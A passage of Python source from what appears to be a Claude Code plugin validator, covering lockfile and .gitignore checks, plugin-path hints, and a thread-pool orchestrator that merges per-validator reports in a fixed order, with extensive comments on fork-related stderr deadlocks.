    Emits a single INFO line listing all detected languages. The caller can
    use the returned dict to pick which linters/toolchains to invoke.

    Returns:
        Mapping of language -> marker file path (may be empty).
    """
    langs = detect_languages(plugin_root)
    if not langs:
        report.info("No language markers detected (pyproject.toml, package.json, Cargo.toml, etc.)")
        return langs
    names = sorted(langs.keys())
    # Build a concise one-line summary for the report
    summary = ", ".join(f"{name} ({langs[name].name})" for name in names)
    report.info(f"Detected project languages: {summary}")
    return langs


def validate_lockfiles(plugin_root: Path, report: ValidationReport, detected_languages: dict[str, Path]) -> None:
    """Scan for known lockfiles and flag orphan lockfiles or gitignored lockfiles.

    Emits:
        - NIT: lockfile present but its language was not detected (orphan).
               Usually means a config file was removed but the lockfile was left
               behind, or the plugin inherited a lockfile from a parent repo.
        - WARNING: lockfile present but listed in .gitignore. This defeats the
                   purpose of a lockfile — CI will reinstall with unpinned deps
                   and drift from whatever the developer tested.

    Args:
        plugin_root: Plugin directory.
        report: Where to record findings.
        detected_languages: Output from detect_languages() — used to determine
            whether each lockfile has a matching detected language.
    """
    lockfiles = detect_lockfiles(plugin_root)
    if not lockfiles:
        return

    # Parse the .gitignore so we can detect lockfiles that are being filtered
    # out before they reach CI. Use the project-local filter to pick up nested
    # rules as well (it handles walking up to find parent .gitignores).
    gitignore_path = plugin_root / ".gitignore"
    ignored_patterns: list[str] = []
    if gitignore_path.is_file():
        try:
            gi_content = gitignore_path.read_text(encoding="utf-8", errors="replace")
        except OSError:
            gi_content = ""
        for line in gi_content.splitlines():
            s = line.strip()
            if s and not s.startswith("#"):
                ignored_patterns.append(s)

    for lockfile_name, language in sorted(lockfiles.items()):
        rel = lockfile_name
        # Orphan check: lockfile present but no manifest for its language.
        # "js" and "ts" share the same lockfiles — a TypeScript project with
        # only .ts files would still register "ts" (not "js") but its
        # package-lock.json is not orphaned. Treat "js" lockfiles as matched
        # when either "js" or "ts" is detected.
        matched = False
        if language in detected_languages:
            matched = True
        elif language == "js" and "ts" in detected_languages:
            matched = True
        if not matched:
            report.nit(
                f"Lockfile {lockfile_name} present but no {language} project detected — "
                "orphan lockfile (leftover from a removed toolchain?)",
                rel,
            )
            # Still check gitignore status below — both can fire for the same lockfile.

        # Gitignore check: an ignored lockfile will not ship to CI.
        # Use a conservative substring / exact match — we only compare the
        # filename against each active .gitignore entry. Patterns like
        # "*.lock" or "lockfiles/" also match.
        if _lockfile_is_gitignored(lockfile_name, ignored_patterns):
            report.warning(
                f"Lockfile {lockfile_name} is listed in .gitignore — CI will install "
                "with unpinned deps and drift from tested versions",
                rel,
            )


def _lockfile_is_gitignored(lockfile_name: str, patterns: list[str]) -> bool:
    """Cheap check: does any active .gitignore pattern match this lockfile name?

    Uses exact match, substring match, and trivial wildcard expansion. This
    intentionally mirrors the common .gitignore patterns a user would write
    for a lockfile (`uv.lock`, `*.lock`, `/Cargo.lock`) rather than
    implementing the full gitignore grammar.
    """
    lower_name = lockfile_name.lower()
    for pat in patterns:
        # Strip leading slash — anchored pattern, still a basename match
        candidate = pat.lstrip("/")
        if not candidate:
            continue
        # Direct exact match
        if candidate == lockfile_name:
            return True
        # Case-insensitive direct match
        if candidate.lower() == lower_name:
            return True
        # fnmatch glob support (covers *.lock, *lock*, etc.)
        if fnmatch.fnmatch(lockfile_name, candidate):
            return True
        if fnmatch.fnmatch(lower_name, candidate.lower()):
            return True
    return False


def _find_plugin_candidates(root: Path, max_depth: int = 3) -> list[Path]:
    """Scan ``root`` up to ``max_depth`` levels deep for plugin folders.

    A folder counts as a plugin candidate when it has either:
    - ``.claude-plugin/plugin.json`` (CPV-preferred layout), or
    - ``plugin.json`` at the folder root (auto-discovery legacy layout).

    Skips common no-go directories (node_modules, .git, .venv, __pycache__,
    dist, build, _dev suffixed folders, cache) so we don't flood the hint
    with irrelevant hits.
    """
    skip_names = {
        "node_modules",
        ".git",
        ".venv",
        "venv",
        "__pycache__",
        "dist",
        "build",
        "target",
        ".idea",
        ".vscode",
        "tmp",
        "vendor",
        "cache",
    }
    candidates: list[Path] = []

    def _walk(d: Path, depth: int) -> None:
        if depth > max_depth:
            return
        try:
            entries = list(d.iterdir())
        except (OSError, PermissionError):
            return
        # Is this folder itself a plugin?
        if (d / ".claude-plugin" / "plugin.json").is_file() or (d / "plugin.json").is_file():
            if d != root:
                candidates.append(d)
            return  # don't descend further once a plugin root is hit
        for entry in entries:
            if not entry.is_dir():
                continue
            if entry.name in skip_names or entry.name.endswith("_dev"):
                continue
            _walk(entry, depth + 1)

    _walk(root, 0)
    return candidates


def _classify_path(path: Path) -> str:
    """Return a short human-readable classification for a non-plugin path.

    Helps the user understand WHY the path they passed is not a plugin root,
    and what to do next. Used by the "no plugin found" error to give
    targeted guidance (different messages for marketplaces, skills,
    project ``.claude/`` configs, cache directories, etc.).
    """
    name = path.name
    parent_name = path.parent.name if path.parent != path else ""
    # Marketplace folder
    if (path / ".claude-plugin" / "marketplace.json").is_file() or (path / "marketplace.json").is_file():
        return "marketplace"
    # Standalone skill folder (has SKILL.md but NO plugin.json). Easy to confuse
    # with a plugin because both live in "plugin-like" directories.
    if (path / "SKILL.md").is_file() and not (path / ".claude-plugin" / "plugin.json").is_file():
        # Distinguish a skill nested INSIDE a plugin's skills/<name>/ from a truly
        # standalone skill by checking ancestors within 3 levels for plugin.json.
        # Path.parent is always a Path (never None), so the loop terminates on
        # the filesystem-root self-parent check below, not on a None guard.
        ancestor: Path = path.parent
        for _ in range(3):
            if (ancestor / ".claude-plugin" / "plugin.json").is_file():
                return "skill_inside_plugin"
            if ancestor.parent == ancestor:
                break
            ancestor = ancestor.parent
        return "standalone_skill"
    # Project-scoped Claude config (.claude/ in a project root): a dir literally
    # named `.claude` (the canonical marker), OR any dir that structurally looks
    # like one by carrying BOTH settings.json and a plugins/ subdir. The explicit
    # parens disambiguate operator precedence — `and` binds tighter than `or`, so
    # without them the reader cannot tell whether the plugins/ requirement also
    # gates the `.claude` name (it does not, and should not).
    if name == ".claude" or ((path / "settings.json").is_file() and (path / "plugins").is_dir()):
        return "claude_project_config"
    # Global Claude plugin cache
    try:
        if ".claude" in path.parts and "cache" in path.parts:
            return "plugin_cache"
    except ValueError:
        pass
    # Home/projects parent
    if parent_name in {"projects", "Code", "code", "workspace", "dev"}:
        return "dev_parent"
    return "unknown"


def _format_no_plugin_found_hint(plugin_root: Path) -> str:
    """Compose the multi-line error emitted when ``plugin_root`` is not a plugin.

    The output has three parts:
    1. A classified explanation of what the path looks like (marketplace,
       ``.claude/`` project config, cache, etc.).
    2. A list of plugin candidates found within 3 levels, ranked by proximity.
    3. A reminder of how to pass the right path.
    """
    lines = [f"Error: No Claude Code plugin found at {plugin_root}"]
    from cpv_launch_hint import cpv_run_command
    classification = _classify_path(plugin_root)
    if classification == "marketplace":
        lines.append(
            "  → This path looks like a MARKETPLACE (has marketplace.json), not a plugin. "
            "Use `validate_marketplace.py` for marketplaces, or pick a plugin subfolder for `validate_plugin.py`."
        )
    elif classification == "standalone_skill":
        lines.append(
            "  → This path looks like a STANDALONE SKILL (has SKILL.md, no plugin.json). "
            "Skills and plugins are different things — skills are single folders dropped into "
            "`~/.claude/skills/` (user scope) or `<project>/.claude/skills/` (project/local scope), "
            "and do NOT need a marketplace or plugin.json. If you want to validate a skill, use "
            "`validate_skill.py` or the `cpv-skill-validation-agent`. If you meant to scaffold this as a "
            "full plugin, you need to wrap it in a plugin folder with `.claude-plugin/plugin.json` first."
        )
    elif classification == "skill_inside_plugin":
        lines.append(
            "  → This path is a SKILL INSIDE A PLUGIN (has SKILL.md; a parent folder has plugin.json). "
            "`validate_plugin.py` wants the PLUGIN root, not the skill. Use `validate_skill.py` to "
            "validate this skill on its own, or move up to the plugin root (the ancestor folder with "
            "`.claude-plugin/plugin.json`) to validate the whole plugin."
        )
    elif classification == "claude_project_config":
        lines.append(
            "  → This path looks like a project-scoped `.claude/` config directory. That holds INSTALLED "
            "plugin metadata (`.claude/plugins/cache/`), NOT plugin sources. Point to the source folder you "
            "maintain (the one with `.claude-plugin/plugin.json`)."
        )
    elif classification == "plugin_cache":
        lines.append(
            "  → This path looks like the global Claude plugin cache (~/.claude/plugins/cache/). That is a "
            "read-only copy created at install time, not a source. Point to the plugin's source repo/folder."
        )
    elif classification == "dev_parent":
        lines.append(
            "  → This path looks like a dev parent folder (projects/, Code/, workspace/, dev/). "
            "It is not the plugin itself — the plugin lives in a subfolder."
        )
    candidates = _find_plugin_candidates(plugin_root, max_depth=3)
    if candidates:
        lines.append("")
        if len(candidates) == 1:
            c = candidates[0]
            rel = c.relative_to(plugin_root) if c.is_relative_to(plugin_root) else c
            lines.append(f"  Did you mean: {rel}   (full path: {c})")
            lines.append(f"  Try:  {cpv_run_command('remote_validation.py', 'plugin', str(c))}")
        else:
            lines.append(f"  Found {len(candidates)} plugin candidate(s) under this path:")
            for c in candidates[:10]:
                rel = c.relative_to(plugin_root) if c.is_relative_to(plugin_root) else c
                lines.append(f"    - {rel}   (full path: {c})")
            if len(candidates) > 10:
                lines.append(f"    ... and {len(candidates) - 10} more")
            lines.append("  Pass one of the above paths to validate a specific plugin.")
    else:
        lines.append("")
        lines.append(
            "  No plugin folders were found within 3 levels. Expected layout: "
            "`<plugin-root>/.claude-plugin/plugin.json`. Check the path and try again, "
            "or run the scaffolder (`generate_plugin_repo.py`) to create a new plugin here."
        )
    return "\n".join(lines)


# =============================================================================
# Orchestrator parallelism — task #384
# =============================================================================
#
# WHY threads, not processes:
#   * Many individual validators ALREADY use ProcessPoolExecutor internally
#     (validate_skill, validate_security, validate_hook, …). Nesting another
#     ProcessPoolExecutor at the orchestrator layer either deadlocks on
#     daemon-process restrictions or wastes memory by spawning O(N*M)
#     workers. A ThreadPoolExecutor at the outer layer DISPATCHES the
#     validators concurrently while letting each one keep its own
#     internal process pool — the Python-side cost is the GIL during
#     orchestrator-thread coordination, which is negligible.
#   * The actual CPU-bound work is INSIDE the validators (regex scanning,
#     AST walking, subprocess linters). The orchestrator thread mostly
#     waits on subprocess + IO completion, where the GIL is released.
#
# WHY per-validator private reports:
#   * Each validator's `report.add(...)` calls mutate a shared list. Two
#     threads appending concurrently to the same list is technically safe
#     (list.append is atomic under the GIL) but ORDER becomes
#     non-deterministic — interleavings differ across runs and the parity
#     gate against the serial baseline fails.
#   * Giving each validator its own ValidationReport, then merging them
#     into the umbrella report IN THE SAME ORDER as the serial code's
#     call sequence, guarantees BIT-IDENTICAL output to the serial path
#     regardless of which validator finished first.
#
# WHY a fixed worker cap:
#   * We don't want to flood the system with N validators × M internal
#     pool workers. The orchestrator pool is set to len(validators) so
#     every task gets to start; concurrency at the orchestrator layer
#     is bounded by the validator count (~30), and the actual CPU
#     parallelism comes from the validators' own pools.
# =============================================================================


def _orchestrator_parallel_enabled() -> bool:
    """Read CPV_ORCHESTRATOR_PARALLEL env-var.

    Returns False when set to "0" / "false" / "no" / "off" (case-insensitive);
    any other value or unset → True (default = parallel).

    Mirrors the convention established by ``CPV_HOOK_PARALLEL`` in
    ``validate_hook.py`` so users / CI scripts have a uniform on/off switch
    for the whole concurrency stack.
    """
    val = os.environ.get("CPV_ORCHESTRATOR_PARALLEL")
    if val is None:
        return True
    return val.strip().lower() not in {"0", "false", "no", "off"}


def _make_validator_report() -> ValidationReport:
    """Create a fresh per-validator ValidationReport.

    Factored out so a future refactor (e.g. tracking which validator
    produced which finding for diagnostics) can swap in a subclass
    without touching the orchestrator loop body.
    """
    return ValidationReport()


def _serial_phase(name: str, callable_: Any, *args: Any, **kwargs: Any) -> Any:
    """Run a SERIAL orchestrator step wrapped in #180 progress markers.

    The parallel batch gets its markers from ``_run_parallel_batch``; the
    serial Phase 1 / Phase 3 steps run outside it, and a hang in one of
    those would otherwise be just as unattributable as before. Exceptions
    propagate unchanged — this only observes.

    A serial step is measured HERE because here IS where the work happens:
    nothing else runs between ``started`` and the ``finally``, so the elapsed
    time is the step's own. That is exactly the property the parallel batch
    could not have from its dispatcher, which is why #211 happened.
    """
    emit_phase_start(name)
    started = time.monotonic()
    try:
        return callable_(*args, **kwargs)
    finally:
        emit_phase_done(name, time.monotonic() - started)


def _run_one_validator(
    name: str,
    callable_: Any,
    plugin_root: Path,
    args_kwargs: tuple[tuple, dict] = ((), {}),
) -> tuple[str, ValidationReport, Exception | None]:
    """Run a single validator with its own private report, capturing errors.

    Returns ``(name, sub_report, error_or_None)``. The orchestrator merges
    ``sub_report`` into the umbrella report in deterministic order; ``error``
    is surfaced as a MINOR on the umbrella when non-None so a buggy
    validator never crashes the whole run (matches the boundary-error
    pattern used by ``_run_xref_in_pipeline`` and ``_run_cache_audit_separate``).
    """
    sub_report = _make_validator_report()
    pos_args, kw_args = args_kwargs
    # NO progress markers here — see _run_parallel_batch. This function runs on
    # a worker THREAD, and writing to stderr from a worker thread deadlocked
    # every Linux run.
    try:
        callable_(plugin_root, sub_report, *pos_args, **kw_args)
        return (name, sub_report, None)
    except Exception as exc:  # noqa: BLE001 — defensive boundary, must not crash orchestrator
        return (name, sub_report, exc)


def _run_one_validator_timed(
    name: str,
    callable_: Any,
    plugin_root: Path,
    args_kwargs: tuple[tuple, dict] = ((), {}),
) -> tuple[tuple[str, ValidationReport, Exception | None], float]:
    """Run one validator and return its result plus ITS OWN wall-clock cost.

    Issue #211: a phase's duration has to be measured AROUND THAT PHASE'S WORK,
    and the only thread that can do that is the one doing the work. The
    dispatcher cannot: it stamps t0 at SUBMIT time (before the task is
    necessarily picked up) and t1 when its collect loop REACHES that future, so
    every member of a concurrently-dispatched batch inherits the batch's wall
    time. Measured on CPV's own tree before this fix: 30 phases collapsed into
    clusters of identical values — 6 at 82.4s, 6 at 28.6s, 4 at 82.7s — with
    `validate_license` and `validate_readme` both claiming 82.7s. The reporter
    saw the same shape at 27 phases × ~601.2s. That is precisely the number the
    instrumentation exists to produce, and it was the batch's, not the phase's.

    So the worker times itself and RETURNS the number; the dispatching thread
    prints it. The split is NOT stylistic — a worker thread must never write to
    stderr (see the fork/mutex deadlock documented in ``_run_parallel_batch``),
    so measuring here and emitting there is the only shape that is accurate AND
    fork-safe. Deliberately NO progress marker is emitted in this function, for
    the same reason.

    Errors are still swallowed by ``_run_one_validator``, so the duration is
    reported for a crashed validator too — a crash is a phase that FINISHED.
    """
    started = time.monotonic()
    result = _run_one_validator(name, callable_, plugin_root, args_kwargs)
    return result, time.monotonic() - started


def _run_parallel_batch(
    tasks: list[tuple[str, Any, tuple[tuple, dict]]],
    plugin_root: Path,
    main_report: ValidationReport,
) -> None:
    """Dispatch ``tasks`` to a ThreadPoolExecutor and merge in input order.

    ``tasks`` is a list of ``(name, callable, (pos_args, kw_args))`` tuples.
    Each task gets its own ``ValidationReport``; after all tasks complete,
    the per-task reports are merged into ``main_report`` in the order tasks
    appear in the list — NOT in completion order — so the final result
    sequence is identical to the equivalent serial loop.

    Errors raised by a validator are caught and surfaced as a MINOR finding
    on the umbrella report; the rest of the batch proceeds.
    """
    if not tasks:
        return

    # Lazy import — only pay the cost when parallel mode is actually used.
    from concurrent.futures import ThreadPoolExecutor, as_completed

    # n_workers = len(tasks) lets every validator start immediately. The
    # outer pool only dispatches; the inner ProcessPool inside each
    # validator is what consumes CPU. Capping further would just serialize
    # validators that could otherwise overlap their IO + subprocess waits.
    n_workers = max(1, len(tasks))

    # future_to_index lets us merge in input order (results[i] for i in 0..N-1)
    # rather than completion order — preserves the serial-path's result
    # sequence for the parity gate.
    results: list[tuple[str, ValidationReport, Exception | None] | None] = [None] * len(tasks)

    # Issue #180 progress markers are emitted HERE, on the DISPATCHING thread,
    # never inside the workers.
    #
    # WHY THIS MATTERS (v3.23.0 shipped it the other way and deadlocked every
    # Linux CI run): several validators fork process pools internally, and on
    # Linux multiprocessing defaults to FORK. Forking a multithreaded process
    # copies mutex state — so if any worker thread happens to hold sys.stderr's
    # internal lock at the instant another validator forks, the child inherits
    # that lock HELD BY A THREAD THAT DOES NOT EXIST THERE and hangs on its
    # first write. macOS defaults to spawn, which is why a fully green local
    # suite proved nothing about this.
    #
    # Emitting from the dispatching thread keeps the diagnostic contract intact
    # — a killed run still ends with STARTs that never got a DONE — while no
    # worker thread ever touches stderr.
    #
    # WHAT THE DISPATCHER MAY NOT DO IS *MEASURE* (issue #211). The elapsed time
    # it can see is submit-to-collect, which for a concurrent batch is the
    # BATCH's wall time, not the phase's — so every member reported the same
    # number and the log could not answer the one question it exists for
    # ("which phase was slow?"). The worker now measures its own t0/t1 and
    # RETURNS the duration (`_run_one_validator_timed`); this thread only
    # prints it. Measuring where the work happens, emitting where it is safe.
    #
    # The SLOT id `[wNN]` on both markers is #211's cheap second ask. The pool
    # is sized to one worker per task, so a slot is the unit of concurrency: a
    # START carrying `[w07]` with no matching DONE names exactly which
    # concurrent unit was still in flight when a run was killed, even if several
    # phases happen to share a duration. It is per-TASK by construction, so the
    # pool recycling an OS thread whose previous task finished cannot confuse
    # the attribution. The name stays the FIRST whitespace-delimited field of
    # both markers, so every existing `START (\S+)` / `DONE  (\S+)` consumer
    # keeps parsing exactly what it parsed before.
    def _marker(idx: int) -> str:
        return f"{tasks[idx][0]} [w{idx:02d}]"

    with ThreadPoolExecutor(max_workers=n_workers, thread_name_prefix="cpv-orch") as executor:
        future_to_index = {}
        submitted_at: dict[int, float] = {}
        for idx, (name, fn, args) in enumerate(tasks):
            emit_phase_start(_marker(idx))
            submitted_at[idx] = time.monotonic()
            future_to_index[executor.submit(_run_one_validator_timed, name, fn, plugin_root, args)] = idx

        # COMPLETION order, not submit order — the other half of #211. Iterating
        # `future_to_index` in submit order meant `future.result()` on task 0
        # blocked until the slowest task in the batch had finished, by which
        # time every later future was already done: their DONE lines all landed
        # in one burst at the end of the batch, timestamped as if each phase had
        # taken the whole batch. `as_completed` yields each future when it
        # actually completes, so a DONE now appears when its phase finishes.
        # The MERGE below is still strictly input-ordered, so the report's
        # result sequence is unchanged.
        for future in as_completed(future_to_index):
            idx = future_to_index[future]
            # Dispatcher fallback, computed FIRST so the `finally` can always
            # emit something even if `result()` raises a BaseException. It is
            # the submit-relative time — i.e. the wrong-by-construction number
            # #211 is about — and it is used ONLY when the worker never got to
            # report its own, which cannot happen while `_run_one_validator`
            # catches its own exceptions.
            elapsed = time.monotonic() - submitted_at[idx]
            try:
                results[idx], elapsed = future.result()
            except Exception as exc:  # noqa: BLE001 — last-resort defensive
                # Should never fire because _run_one_validator catches its
                # own exceptions, but if the future itself errors we mark
                # the slot with an error rather than letting the merge fail.
                name = tasks[idx][0]
                results[idx] = (name, _make_validator_report(), exc)
            finally:
                # DONE on both paths: a validator that crashed still FINISHED,
                # and is not what a killed job was stuck on. Leaving its START
                # unmatched would point triage at the wrong phase.
                emit_phase_done(_marker(idx), elapsed)

    # Merge in input order. The serial baseline's result sequence is
    # task[0].results ++ task[1].results ++ ... ++ task[N-1].results.
    for slot in results:
        assert slot is not None, "parallel batch internal invariant: every task must produce a slot"
        slot_name, sub_report, slot_exc = slot
        main_report.merge(sub_report)
        if slot_exc is not None:
            # A comprehensive validator that crashed mid-run is an INDETERMINATE
            # result: whatever findings it would have produced (potentially
            # CRITICAL — e.g. the xref validator owns RC-GHOST-DISPATCH-001) are
            # lost. Surfacing the crash at MAJOR (not MINOR) keeps the verdict
            # blocking/INVALID so a validator bug cannot silently let a bad
            # plugin pass, while the rest of the batch still proceeds (we do not
            # re-raise). This mirrors the fail-closed posture of the gitmodules
            # import-failure path (CRITICAL) — a crash is never a clean pass.
            main_report.major(f"Validator '{slot_name}' crashed: {type(slot_exc).__name__}: {slot_exc}")


def _run_xref_in_pipeline(plugin_root: Path, report: ValidationReport) -> None:
    """Run cross-reference validation and merge findings into the main report.

    Per TRDD-25b9be90, ghost-agent dispatch detection (RC-GHOST-DISPATCH-001
    CRITICAL) lives in validate_xref.py. Wiring its findings into the main
    `validate_plugin` pipeline makes them visible to `cpv-validate-plugin`
    and every consumer of the main report.

    Args:
        plugin_root: Root path of the plugin being validated.
        report: The main validation report to merge findings into.
    """
    try:
        from validate_xref import validate_cross_references
    except ImportError as e:
        report.minor(f"Cross-reference validator unavailable: {e}")
        return

    try:
        xref_report = validate_cross_references(plugin_root)
    except Exception as e:  # noqa: BLE001 — defensive boundary
        # MAJOR: the xref validator owns RC-GHOST-DISPATCH-001 (CRITICAL). A
        # crash here loses that check — surface it as a blocking finding so the
        # verdict cannot pass on an indeterminate cross-reference scan.
        report.major(f"Cross-reference validation crashed: {type(e).__name__}: {e}")
        return

    # Merge results into the main report. Each ValidationResult is
    # appended verbatim — severity and message strings are preserved.
    for result in xref_report.results:
        report.results.append(result)


def _run_dependencies_in_pipeline(plugin_root: Path, report: ValidationReport) -> None:
    """Run the dependency-graph (cascade) validator and merge findings.

    Per TRDD-747d7bbc (CC v2.1.143 plugin dependency cascade detection):
    catches broken dependency-graph states (cycles, missing deps, a dep
    pointing at a disabled plugin) statically, before the user ever runs
    ``claude plugin disable/install/enable`` and hits the runtime refusal.

    Runs with NO marketplace context (this validator sees only the plugin
    under test), so unresolvable deps report at the standalone MAJOR tier
    rather than the marketplace-context CRITICAL tier — §2 of the TRDD.
    Short-circuits to zero cost when the plugin declares no ``dependencies``
    (§8 acceptance criterion 2).
    """
    try:
        from validate_dependencies import validate_dependencies
    except ImportError as e:
        report.minor(f"Dependency-graph validator unavailable: {e}")
        return

    try:
        validate_dependencies(plugin_root, None, report)
    except Exception as e:  # noqa: BLE001 — defensive boundary
        report.minor(f"Dependency-graph validation crashed: {type(e).__name__}: {e}")


def _derive_cache_report_path(main_report_path: Path) -> Path:
    """Sibling path for the separate cache-audit report.

    ``…/validate_plugin/<ts>-<slug>.md`` → ``…/<ts>-<slug>-cache-audit.md``
    (same directory as the main report — no assumption about the reports_dev/
    tree layout, so it works whatever path the launcher passed).
    """
    return main_report_path.with_name(f"{main_report_path.stem}-cache-audit{main_report_path.suffix}")


def _run_cache_audit_separate(plugin_root: Path, main_report_path: str | None, report: ValidationReport) -> str | None:
    """CALL (not integrate) the cache validator: write its own report + a pointer.

    Per the user's design choice (TRDD-25b9be90 follow-up, v2.102.0): the cache
    audit (CA-01..CA-07, all WARNING since v2.102.0) runs as a SEPARATE step
    that writes its OWN report file. Only a one-line pointer lands in the main
    report — the cache findings never enter the main report's results, counts,
    or VALID/INVALID verdict (a failure to WRITE the cache report is a MAJOR
    [RC-REPORT-OUTPUT-001], issue #315). The standalone ``cpv-cache-optimize`` audit/fix
    commands remain the way to act on these findings.

    Returns the one-line pointer string (also added to ``report`` as INFO so it
    appears in the saved main report) or ``None`` when the audit was skipped.
    """
    # Marketplace-only trees have no plugin.json — the cache scanner would just
    # emit a CRITICAL "no plugin.json"; skip rather than write a noise report.
    if not (plugin_root / ".claude-plugin" / "plugin.json").is_file():
        return None

    try:
        from validate_cache import print_results as cache_print_results  # noqa: PLC0415
        from validate_cache import scan_plugin_for_cache  # noqa: PLC0415
    except ImportError as e:
        report.info(f"Cache audit skipped (validator unavailable): {e}")
        return None

    try:
        cache_report = scan_plugin_for_cache(plugin_root)
    except Exception as e:  # noqa: BLE001 — defensive boundary, audit must never abort the main run
        report.info(f"Cache audit skipped (error: {e})")
        return None

    warning_count = sum(1 for r in cache_report.results if getattr(r, "level", None) == "WARNING")

    if main_report_path:
        cache_path = _derive_cache_report_path(Path(main_report_path))
        # Write-only: capture the verbose render WITHOUT printing a second
        # compact summary (we only want a one-line pointer, not a full block).
        import io  # noqa: PLC0415

        old_stdout = sys.stdout
        sys.stdout = buffer = io.StringIO()
        try:
            cache_print_results(cache_report, True)
        finally:
            sys.stdout = old_stdout
        # Atomic write: tmp sibling + os.replace, matching the canonical
        # save_report_and_print_summary pattern. A bare write_text leaves a
        # truncated/partial report on disk if the process is interrupted
        # mid-write, and a reader would then consume a corrupt cache report.
        tmp_cache_path = cache_path.with_suffix(cache_path.suffix + ".tmp")
        try:
            cache_path.parent.mkdir(parents=True, exist_ok=True)
            tmp_cache_path.write_text(buffer.getvalue())
            os.replace(tmp_cache_path, cache_path)
        except OSError as exc:
            # Issue #315: an unwritable report dir (PermissionError, ENOSPC, a file
            # where a dir should be) raised out of _serial_phase as a traceback and
            # no report at all. Fail CLOSED instead: remove the partial tmp, record a
            # MAJOR (blocks the verdict; main() computes the exit code after this
            # phase) and return no pointer, so no "see <path>" receipt is printed for
            # a file that does not exist. The errno name only, never the path (a
            # host path in the report would leak the local layout). Prefix shared
            # with the main-report save fix (Batch 2) by contract.
            import errno as _errno  # noqa: PLC0415

            try:
                tmp_cache_path.unlink(missing_ok=True)
            except OSError:
                pass  # best effort; the MAJOR below is the signal either way
            reason = _errno.errorcode.get(exc.errno or 0, type(exc).__name__)
            report.major(f"[RC-REPORT-OUTPUT-001] cache-audit report could not be written: {reason}")
            return None
        if warning_count:
            pointer = f"Cache audit: {warning_count} WARNING(s) (CA-01..CA-07, non-blocking) — see {cache_path}"
        else:
            pointer = f"Cache audit: clean (0 cache-discipline warnings) — see {cache_path}"
    else:
        # No --report path to anchor a sibling file. Surface a one-line count
        # only; the dedicated `cpv-cache-optimize` command writes a real report.
        if warning_count:
            pointer = (
                f"Cache audit: {warning_count} WARNING(s) (CA-01..CA-07, non-blocking) — "
                "run `cpv-cache-optimize` (or pass --report) to save the cache report"
            )
        else:
            pointer = "Cache audit: clean (0 cache-discipline warnings)"

    report.info(pointer)
    return pointer


def main() -> int:
    """Main entry point.

    First action: verify CPV's own source has not been tampered with
    by checking each validator file's SHA256 against the GitHub
    canonical manifest for the running plugin version. Exits with
    code 2 on mismatch — a tampered validator cannot be trusted.
    """
    from _plugin_verify_hashes import verify_self_integrity  # noqa: PLC0415

    verify_self_integrity(quiet=True)

    check_remote_execution_guard()

    # NOTE (#190, TRDD-IZ4GB2KF): the wall-clock watchdog is NOT armed here.
    # main() is called in-process by tests and by remote_validation.py, and an
    # arm inside main() leaked a live 1800s timer into the pytest suite that
    # later killed it with os._exit(124). The arm lives at the process entry
    # points only: the __main__ block below (via _run_cli) and
    # remote_validation.py main() itself.

    from cpv_validation_common import launcher_epilog

    parser = argparse.ArgumentParser(
        description="Validate a Claude Code plugin against all validation rules.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "This is the main entry point. It orchestrates all 17 sub-validators.\n"
            "Security: the in-process pass is the native skillaudit port (mandatory,\n"
            "in-process). The full validate_security 27-Check suite is a separate\n"
            "standalone CLI run by the publish pipeline / `cpv-validate-security`.\n\n" + launcher_epilog("plugin")
        ),
    )
    parser.add_argument(
        "--verbose",
        "-v",
        action="store_true",
        help="Show all results including passed checks",
    )
    parser.add_argument("--json", action="store_true", help="Output as JSON")
    parser.add_argument(
        "--marketplace-only",
        action="store_true",
        help="Skip plugin.json requirement (for strict=false marketplace distribution)",
    )
    # TRDD-AQDK6633: set by the pre-install scan for an unpacked archive. A flag, not an environment variable:
    # a dropped variable fails open silently, an unknown flag fails the scan. It can only ADD scanning.
    parser.add_argument(
        "--distrust-git",
        action="store_true",
        help="Do not believe any .git in the scanned tree (it came inside an archive): scan every file",
    )
    parser.add_argument(
        "--skip-platform-checks",
        nargs="*",
        metavar="PLATFORM",
        help="Skip platform-specific checks (e.g., --skip-platform-checks windows). Valid platforms: windows, macos, linux. Use without args to skip all.",
    )
    parser.add_argument("--strict", action="store_true", help="Strict mode — NIT issues also block validation")
    parser.add_argument("--no-color", action="store_true", help="Disable ANSI color codes in output")
    parser.add_argument(
        "--report", type=str, default=None, help="Save detailed report to file, print only summary to stdout"
    )
    # TRDD-20108ab7 (2026-05-10): explicit hosting-marketplace override.
    # When passed, the plugin's cross-marketplace dep allowlist is checked
    # against THIS marketplace.json instead of the auto-discovered one.
    # Useful for CI where the plugin lives outside its production marketplace
    # tree (e.g. a worktree, a packed tarball, or a freshly cloned PR).
    parser.add_argument(
        "--marketplace-context",
        type=str,
        default=None,
        metavar="PATH",
        help=(
            "Path to a marketplace.json (or its containing directory) that "
            "should be treated as the plugin's hosting marketplace for "
            "cross-marketplace dependency-allowlist enforcement. Overrides "
            "auto-discovery. See plugin-dependencies.md:54-79."
        ),
    )
    parser.add_argument("path", nargs="?", help="Plugin root path (default: parent of scripts/)")
    args = parser.parse_args()

    # Disable ANSI colors when --no-color is passed or stdout is not a TTY.
    # Use the set_color_enabled() helper instead of mutating COLORS — direct
    # mutation is shared-state pollution that flares under pytest-xdist
    # parallel workers (one worker's --no-color clobbers COLORS for every
    # subsequent colorize() call by any other test in the same process).
    if args.no_color or not (hasattr(sys.stdout, "isatty") and sys.stdout.isatty()):
        import cpv_validation_common

        cpv_validation_common.set_color_enabled(False)

    # Determine plugin root — always resolve to absolute path so relative_to() works
    if args.path:
        plugin_root = Path(args.path).resolve()
    else:
        plugin_root = Path(__file__).resolve().parent.parent

    # WHY here (lane-534 / TRDD-HD4ANIV5): the checks below start scanners and helpers by bare name, so the
    # target tree (and its marked ancestors) leaves CPV own PATH before the first spawn. The raw argument keeps
    # a symlinked spelling of the root.
    cpv_validation_common.harden_process_path([plugin_root, *([args.path] if args.path else [])])

    # Before any file is looked at (and before plugin_root may narrow to a version subfolder, which stays covered).
    if args.distrust_git:
        distrust_git_in(plugin_root)
    if not plugin_root.is_dir():
        # Typo-tolerant hint: scan the parent for similarly-named folders
        # that DO exist, so a mistyped path gets a "did you mean" suggestion.
        msg = [f"Error: {plugin_root} is not a directory (or does not exist)"]
        parent = plugin_root.parent
        if parent.is_dir() and parent != plugin_root:
            target_name = plugin_root.name.lower()
            try:
                siblings = [d for d in parent.iterdir() if d.is_dir() and not d.name.startswith(".")]
            except (OSError, PermissionError):
                siblings = []
            near = [d for d in siblings if target_name in d.name.lower() or d.name.lower() in target_name]
            if near:
                msg.append("  Did you mean one of these?")
                for d in near[:5]:
                    msg.append(f"    - {d}")
